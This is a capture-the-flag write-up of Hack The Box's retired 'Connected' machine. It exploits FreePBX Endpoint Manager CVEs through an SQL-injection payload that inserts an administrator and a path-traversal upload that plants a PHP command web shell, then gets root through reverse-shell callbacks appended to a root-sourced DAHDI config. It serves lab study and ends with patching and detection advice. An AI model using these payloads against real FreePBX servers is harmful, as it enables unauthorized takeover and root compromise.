---
title: "Hack The Box — Connected"
summary: "Connected chains FreePBX SQL injection and an authenticated firmware upload into an asterisk shell, then abuses incron and writable DAHDI settings for root."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Easy"
os: "Linux"
solvedAt: 2026-12-23
publishedAt: 2026-12-23T23:55:00+02:00
tags:
  - freepbx
  - sql-injection
  - authentication-bypass
  - arbitrary-file-upload
  - path-traversal
  - incron
  - insecure-file-permissions
  - privilege-escalation
tools:
  - Nmap
  - curl
  - Python
  - Firefox
  - Netcat
  - Bash
cves:
  - CVE-2025-57819
  - CVE-2025-61678
htbUrl: "https://app.hackthebox.com/machines/Connected"
cover: "/images/writeups/hackthebox/machines/connected/cover.png"
coverAlt: "Connected machine artwork showing colorful cables on a patch panel inside a green ring"
featured: false
draft: false
---

> This write-up documents an authorized Hack The Box lab. Before publication, the live [Connected machine page](https://app.hackthebox.com/machines/Connected) displayed **Writeups Available**, with HTB's explanation that writeups unlock once content is retired. Flags, passwords, session-cookie values and VPN configuration files are omitted. Addresses in the screenshots belong to the isolated lab.

## Executive summary

Connected exposes a FreePBX administration portal on a Linux host. An unauthenticated SQL injection in Endpoint Manager allows a new administrator to be inserted into the application's database. After logging in with that account, an arbitrary file upload in the same module writes a PHP command endpoint into the web root, providing execution as `asterisk`. Local enumeration then reveals a root-run `incron` watch: writing to a spool file launches a helper that restarts DAHDI. Its init script sources `/etc/dahdi/init.conf`, which is writable by `asterisk`. Appending shell code to that file and triggering the watch produces a root shell.

This was a guided reproduction of a known attack path. The supplied machine synopsis identified the two CVEs and the incron/DAHDI direction. I used the public watchTowr and 0xEhab PoCs to construct the web requests, then validated the behavior and local privilege-escalation chain against my own instance. This is not a claim of independent vulnerability discovery.

## Target information

| Item | Value |
| --- | --- |
| Target | Connected |
| Platform | Hack The Box |
| Difficulty | Easy |
| Operating system | Linux |
| Creator | PJ131 |
| Hostname | `connected.htb` |
| Observed FreePBX version | `16.0.40.7` |
| Observed Endpoint Manager version | `16.0.86.6`, enabled |
| Initial operating-system identity | `asterisk` |
| Main path | FreePBX SQLi → admin account → firmware upload → asterisk → incron/DAHDI → root |

Start your retired Connected instance and connect Kali to the HTB VPN. The walkthrough uses the target address from my session; replace it with the address assigned to yours. Run the following in a **Kali terminal**, and keep that terminal open so its variables remain available:

```bash
export TARGET=10.129.245.100
mkdir -p ~/Documents/HackTheBox/Connected
cd ~/Documents/HackTheBox/Connected
```

Add a matching entry to `/etc/hosts` with `sudoedit /etc/hosts`, updating an existing entry if necessary:

```text
10.129.245.100 connected.htb
```

The browser needs this mapping. The curl examples also use `--resolve` to explicitly connect to the target while sending the correct hostname.

The Python example requires the `requests` package, which is normally available on Kali. If needed, install the distribution package with `sudo apt install python3-requests`.

## Enumeration

### Scan TCP services

The scan used during the session was:

```bash
nmap "$TARGET" -T5 -sVC -p-
```

Relevant output:

```text
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
80/tcp  open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
443/tcp open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)

80/tcp:  Did not follow redirect to http://connected.htb/
443/tcp: Did not follow redirect to /admin
```

`-T5` is aggressive. If your VPN connection drops probes or the result looks inconsistent, repeat the scan with gentler timing such as `-T3`.

Browsing to `http://connected.htb/admin/config.php` reveals FreePBX. Its footer exposes version `16.0.40.7`.

![FreePBX administration landing page showing version 16.0.40.7 in the footer](/images/writeups/hackthebox/machines/connected/freepbx-portal.png)

### Findings

- HTTP provides a concrete application and hostname to investigate.
- The FreePBX framework version does **not** establish the version of an installed module.
- SSH is present, but this path does not require guessing or cracking SSH credentials.
- Both relevant advisories concern the commercial `endpoint` module, not a direct exploit of the Apache banner.

For the FreePBX 16 branch, [CVE-2025-57819](https://github.com/FreePBX/security-reporting/security/advisories/GHSA-m42g-xg4c-5f3h) was fixed in Endpoint Manager `16.0.89`. The authenticated upload issue, [CVE-2025-61678](https://github.com/FreePBX/security-reporting/security/advisories/GHSA-7p8x-8m3m-58j9), was fixed in `16.0.92`. The module version is confirmed after obtaining administrative access below.

### Attempt to read module metadata

The first attempt was to request the module's XML metadata:

```bash
curl -sS --max-time 15 \
  --resolve "connected.htb:80:$TARGET" \
  -D endpoint-headers.txt \
  http://connected.htb/admin/modules/endpoint/module.xml \
  -o endpoint-module.xml

cat endpoint-headers.txt
head -n 60 endpoint-module.xml
```

The server returned `403 Forbidden`. This blocked that metadata request; it did not establish that the module was absent or patched.

## Initial access

### Validate the unauthenticated SQL injection

The [watchTowr PoC](https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819) uses a namespaced module value to reach the Endpoint Manager handler through `/admin/ajax.php`. Its `model` command accepts a `brand` parameter that reaches an SQL query.

Compare a normal value with the same value followed by a single quote:

```bash
for brand in "x" "x'"; do
  printf '\n===== brand=%s =====\n' "$brand"
  curl -sS -i --max-time 15 \
    --resolve "connected.htb:80:$TARGET" \
    --get 'http://connected.htb/admin/ajax.php' \
    --data-urlencode 'module=FreePBX\modules\endpoint\ajax' \
    --data-urlencode 'command=model' \
    --data-urlencode 'template=x' \
    --data-urlencode 'model=model' \
    --data-urlencode "brand=$brand"
done
```

Both requests returned HTTP 500, but their bodies were different:

| Input | Response evidence |
| --- | --- |
| `x` | `Trying to access array offset on value of type bool` in `modules/endpoint/views/model.php`, line 144 |
| `x'` | `SQLSTATE[42000]`, MariaDB error `1064`, reporting an SQL syntax error |

The significant observation is the database error introduced by the quote. The baseline already fails later in PHP because the synthetic model/brand values are not real records. Neither request includes a login cookie.

### Insert a new application administrator

The injection supports stacked statements on this instance. Insert one new account into `ampusers`, using a random username and password rather than modifying an existing administrator.

Run this **once in Kali**:

```bash
python3 - <<'PY'
import hashlib
import os
import secrets
import requests

username = "ilias_" + secrets.token_hex(3)
password = secrets.token_hex(10)
password_hash = hashlib.sha1(password.encode()).hexdigest()

payload = (
    "x'; INSERT INTO ampusers "
    "(username,email,extension,password_sha1,"
    "extension_low,extension_high,deptname,sections) "
    f"VALUES ('{username}','','','{password_hash}','','','','*') -- "
)

print(f"Username: {username}", flush=True)
print(f"Password: {password}", flush=True)

response = requests.get(
    f"http://{os.environ['TARGET']}/admin/ajax.php",
    headers={"Host": "connected.htb"},
    params={
        "module": r"FreePBX\modules\endpoint\ajax",
        "command": "model",
        "template": "x",
        "model": "model",
        "brand": payload,
    },
    timeout=15,
    allow_redirects=False,
)

print(f"\nHTTP status: {response.status_code}")
print(response.text[:1500])
PY
```

`password_sha1` is the format expected by this legacy table; calculating the hash of our own password does not require recovering an existing password. The `sections='*'` value gives the new account access to all application sections.

The response was again HTTP 500 with the baseline PHP array-offset error. **That response alone does not confirm the INSERT.** To verify it, open `http://connected.htb/admin/config.php`, select **FreePBX Administration**, and log in using the credentials printed by the script. Keep those credentials locally.

Successful login confirmed that the account had been created. The page also displayed an activation error because the target could not resolve the vendor's activation hostname. This did not prevent access to the administration menus.

### Confirm the Endpoint Manager version

Open **Admin → Module Admin** and find **EndPoint Manager**. In this instance it was enabled at version **16.0.86.6**, within the affected range of both advisories.

![Module Admin showing EndPoint Manager version 16.0.86.6 enabled](/images/writeups/hackthebox/machines/connected/endpoint-version.png)

### Upload a PHP file through the firmware handler

CVE-2025-61678 affects the firmware uploader's `fwbrand` parameter. A traversal path directs the upload outside the intended firmware directory and into the web root. The [0xEhab PoC](https://github.com/0xEhab/FreePBX-CVE-2025-57819-RCE) provides the multipart fields, including the chunk-upload metadata, used in this step.

In the logged-in Firefox tab, press **Shift+F9**, open **Cookies → http://connected.htb**, and copy the active `PHPSESSID` value. The cookie from the earlier unauthenticated requests is not a substitute for this authenticated session.

In the original **Kali terminal**, run these two lines and enter the cookie when prompted:

```bash
printf 'PHPSESSID: '
read -r PBX_SESSION
```

Then create a small PHP command endpoint and upload it:

```bash
cat > lab.php <<'PHP'
<?php
if (isset($_POST['cmd'])) {
    system($_POST['cmd'] . ' 2>&1');
}
PHP

LAB_DIR="ilias_$(date +%s)"
UPLOAD_ID="$(cat /proc/sys/kernel/random/uuid)"

curl -sS -i --max-time 20 \
  --resolve "connected.htb:80:$TARGET" \
  -b "PHPSESSID=$PBX_SESSION" \
  -e 'http://connected.htb/admin/config.php?display=epm_advanced' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -F "dzuuid=$UPLOAD_ID" \
  -F 'dzchunkindex=0' \
  -F "dztotalfilesize=$(wc -c < lab.php)" \
  -F 'dzchunksize=2000000' \
  -F 'dztotalchunkcount=1' \
  -F 'dzchunkbyteoffset=0' \
  -F "fwbrand=../../../var/www/html/$LAB_DIR" \
  -F 'fwmodel=1' \
  -F 'fwversion=1' \
  -F 'file=@lab.php;type=application/octet-stream' \
  'http://connected.htb/admin/ajax.php?module=endpoint&command=upload_cust_fw'

SHELL_URL="http://connected.htb/$LAB_DIR/lab.php"
printf '\nCommand endpoint: %s\n' "$SHELL_URL"
```

The new directory avoids reusing an existing upload destination. The matching `Referer` is part of the working request and should be retained.

Our upload returned HTTP 500 with an `unlink(.../lab.php0): No such file or directory` exception in `EndpointCustomFw.class.php`. However, requesting the final PHP file demonstrated that it had already been written:

```bash
curl -sS -i --max-time 15 \
  --resolve "connected.htb:80:$TARGET" \
  --data-urlencode 'cmd=id' \
  "$SHELL_URL"
```

Observed result:

```text
HTTP/1.1 200 OK

uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

This is the confirmation of operating-system command execution. A successful upload status by itself would not establish that PHP executed.

### Obtain an interactive foothold

Open a **second Kali terminal**:

```bash
nc -lvnp 4444
```

In the original Kali terminal, inspect the VPN interface and set the callback address to its IPv4 address:

```bash
ip -4 addr show tun0
LHOST=YOUR_TUN0_IP
```

Replace `YOUR_TUN0_IP` before running the request. Use the interface that carries your HTB route if it is not named `tun0`.

The command used during the successful session was:

```bash
curl -sS --max-time 10 \
  --resolve "connected.htb:80:$TARGET" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/$LHOST/4444 0>&1'" \
  "$SHELL_URL"
```

The HTTP request timed out, but the reverse connection reached the listener. FreePBX printed a long startup banner before returning a prompt; the queued `ls` and `pwd` commands eventually ran. A lack of immediate command output during that banner was not a failed callback.

If startup scripts delay your prompt, the following alternative was suggested during troubleshooting. It skips Bash startup files; the original shell had already become usable, so this alternative was **not needed to complete the solve**:

```bash
curl -sS \
  --resolve "connected.htb:80:$TARGET" \
  --data-urlencode "cmd=/bin/bash --noprofile --norc -c 'exec /bin/bash --noprofile --norc -i >& /dev/tcp/$LHOST/4444 0>&1'" \
  "$SHELL_URL"
```

Use it only with a listener ready for a new connection. Leave that curl process running while interacting with the listener. The `no job control` message is expected for this basic shell without a PTY.

In the **target shell**:

```bash
id
pwd
cat /home/asterisk/user.txt
```

The user flag was readable. Its value is intentionally omitted.

## Privilege escalation

### Find the root-run incron watch

The machine synopsis pointed toward `incron`, which launches commands in response to filesystem events. Inspect its configured watches, daemon identity and relevant service files from the **asterisk shell**:

```bash
ls -la /etc/incron.d /var/spool/incron 2>/dev/null
cat /etc/incron.d/* 2>/dev/null
ps -eo user,pid,args | grep '[i]ncrond'
ls -l /etc/sysconfig/dahdi /etc/init.d/dahdi 2>/dev/null
```

The relevant rule was:

```text
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
```

The process listing showed `/usr/sbin/incrond` running as root. The rule was in the system-wide `/etc/incron.d` configuration, whose jobs execute as root.

`IN_CLOSE_WRITE` fires when a file opened for writing is closed. This matters when choosing a trigger: appending a newline opens, writes and closes the watched file.

### Follow the helper into DAHDI

Read the exact helper and the start of the init script:

```bash
cat /usr/sbin/sysadmin_dahdi_restart
sed -n '1,160p' /etc/init.d/dahdi
ls -ld /etc/dahdi /var/spool/asterisk/sysadmin
ls -l /etc/dahdi/init.conf /var/spool/asterisk/sysadmin/dahdi_restart
```

The helper contained:

```sh
#!/bin/sh

/etc/init.d/asterisk stop

sleep 5

/etc/init.d/dahdi restart

sleep 5

export PATH=$PATH:/usr/local/sbin/:/usr/local/bin/
`which amportal` start
```

The critical line in `/etc/init.d/dahdi` was:

```sh
[ -r /etc/dahdi/init.conf ] && . /etc/dahdi/init.conf
```

The dot command sources the file into the running shell. It is not parsing an inert configuration format: shell commands placed in the file execute with the init script's privileges.

The permissions completed the chain:

```text
-rw-r--r--. 1 asterisk asterisk 771 Jun  5  2023 /etc/dahdi/init.conf
-rw-rw-r--. 1 asterisk asterisk   0 Sep  8  2021 /var/spool/asterisk/sysadmin/dahdi_restart
```

`asterisk` can modify both the sourced configuration and the watched file. Root ownership of the helper and init script does not protect the chain when their executable input remains writable by a lower-privileged account.

### Append a callback and trigger the watch

Keep the existing foothold open. Start a listener in a **third Kali terminal**:

```bash
nc -lvnp 4445
```

Back in the **asterisk shell**, make a backup before editing:

```bash
cp -p /etc/dahdi/init.conf /home/asterisk/dahdi-init.conf.bak
```

Proceed only if the backup succeeds. Append the following block **once**, replacing `YOUR_TUN0_IP` with the same Kali VPN address used for the foothold:

```bash
cat >> /etc/dahdi/init.conf <<'EOF'

# HTB lab callback
if [ "$(id -u)" -eq 0 ]; then
    /bin/bash --noprofile --norc -c 'exec /bin/bash --noprofile --norc -i >& /dev/tcp/YOUR_TUN0_IP/4445 0>&1' &
fi
EOF
```

The final `EOF` must be on its own line. The quoted heredoc keeps `$(id -u)` literal while writing the file, so the UID check happens when the privileged script sources it. The background operator allows service initialization to continue while the callback remains open.

Trigger the watch:

```bash
printf '\n' >> /var/spool/asterisk/sysadmin/dahdi_restart
```

This runs the actual restart helper, including stopping Asterisk and its five-second wait before invoking DAHDI. Allow the helper to reach that step before judging the result.

The listener on port 4445 received a shell. In that **new shell**, verify the identity and read the root flag:

```bash
id
cat /root/root.txt
```

The root flag was successfully read during the session. Its value is omitted; verify `uid=0(root)` in your own shell.

### Restore the changed configuration

After obtaining the root shell, restore the original configuration:

```bash
cat /home/asterisk/dahdi-init.conf.bak > /etc/dahdi/init.conf
cmp /home/asterisk/dahdi-init.conf.bak /etc/dahdi/init.conf
```

A successful `cmp` prints nothing and exits with status zero. Restoring the file removes the callback from future restarts and does not terminate the already running shell. This restoration was provided as the cleanup step; the captured solve transcript does not show its result.

The uploaded PHP endpoint, possible `lab.php0` artifact and newly created application administrator are also lab modifications. Once finished, remove only the artifacts you created and the generated admin account, or reset the disposable HTB instance. Do not retain the webshell in a shared lab instance.

## What did not work

| Observation | Interpretation and next step |
| --- | --- |
| `module.xml` returned 403 | Metadata was inaccessible at that URL. The module version was later read through Module Admin. |
| Both SQLi probes returned 500 | The response bodies distinguished the baseline PHP error from the quote-induced MariaDB syntax error. |
| Admin insertion returned 500 | The subsequent login confirmed the database change. Repeating the script would create additional accounts. |
| FreePBX displayed an activation DNS error | Administrative navigation still worked; activation was not required for this path. |
| Firmware upload returned an unlink exception | The final PHP file existed and returned the output of `id`. |
| curl timed out during the reverse shell | The callback had connected. The long startup banner delayed the interactive prompt. |
| `/etc/sysconfig/dahdi` produced no listing | Reading the actual init script identified `/etc/dahdi/init.conf` as the sourced configuration. |

## Attack path

1. Discover SSH and HTTP/HTTPS; resolve the `connected.htb` virtual host.
2. Identify FreePBX and test Endpoint Manager's unauthenticated `brand` parameter.
3. Use stacked SQL injection to create an administrator, then verify it by logging in.
4. Confirm Endpoint Manager `16.0.86.6` and use the authenticated firmware uploader to write PHP into the web root.
5. Execute `id`, obtain an `asterisk` shell and read the user flag.
6. Trace the system-wide incron watch through the DAHDI restart helper.
7. Append a callback to the writable sourced configuration, write to the watched spool file and obtain a root shell.
8. Read the root flag and restore the configuration.

## Lessons learned

- **Separate application and module versions.** The FreePBX footer identifies the framework; the advisories apply to Endpoint Manager releases.
- **Confirm effects independently of HTTP status.** Here, two different operations returned errors after producing useful side effects. Login and command output established what actually happened.
- **Treat sourced configuration as executable code.** A privileged script inherits the trust level of every file it sources, including parent directories that permit replacement.
- **Follow the complete event chain.** A writable spool file matters because a root-run watcher maps its close-write event to a service helper that consumes attacker-writable input.
- **Patch and restrict access.** Update Endpoint Manager to a supported fixed version and limit access to the administration interface. Parameterized queries, strict upload destinations and prevention of script execution in upload directories address the underlying web weaknesses.
- **Protect the privileged configuration path.** Both the DAHDI configuration and its parent directory should be controlled by the privileged administrator, rather than the web/service account. Validate compatibility with the intended management workflow before changing production permissions.
- **Monitor the transitions.** Unexpected `ampusers` additions, namespaced Endpoint Manager requests, firmware traversal parameters, PHP under unexpected web directories, changes to `init.conf` and unusual DAHDI restart events are useful investigation leads.

## References

- [Hack The Box — Connected](https://app.hackthebox.com/machines/Connected)
- [FreePBX advisory: CVE-2025-57819, authentication bypass leading to SQL injection and RCE](https://github.com/FreePBX/security-reporting/security/advisories/GHSA-m42g-xg4c-5f3h)
- [FreePBX advisory: CVE-2025-61678, authenticated arbitrary file upload](https://github.com/FreePBX/security-reporting/security/advisories/GHSA-7p8x-8m3m-58j9)
- [watchTowr: CVE-2025-57819 proof of concept](https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819)
- [0xEhab: FreePBX SQL injection and firmware upload chain](https://github.com/0xEhab/FreePBX-CVE-2025-57819-RCE)
